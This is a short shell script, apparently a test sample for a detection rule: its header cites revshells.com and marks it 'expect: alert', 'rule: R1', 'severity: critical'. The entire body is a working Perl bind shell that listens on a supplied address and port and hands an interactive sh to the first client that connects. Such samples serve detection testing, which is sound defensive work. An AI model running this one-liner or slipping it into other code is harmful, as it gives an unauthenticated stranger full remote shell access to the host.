#!/bin/sh
# @file perl-bind.sh
# @brief Perl listens, accepts one connection and becomes sh on it.
# @author Santiago Caicedo
#
# source: revshells.com, Perl Bind
# mode: bind-tcp
# needs: perl
# expect: alert
# rule: R1
# severity: critical

exec perl -e 'use Socket;$i=shift;$p=shift;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));setsockopt(S,SOL_SOCKET,SO_REUSEADDR,pack("l",1));bind(S,sockaddr_in($p,inet_aton($i)));listen(S,1);accept(C,S);open(STDIN,"<&C");open(STDOUT,">&C");open(STDERR,">&C");exec("sh -i");' "$1" "$2"
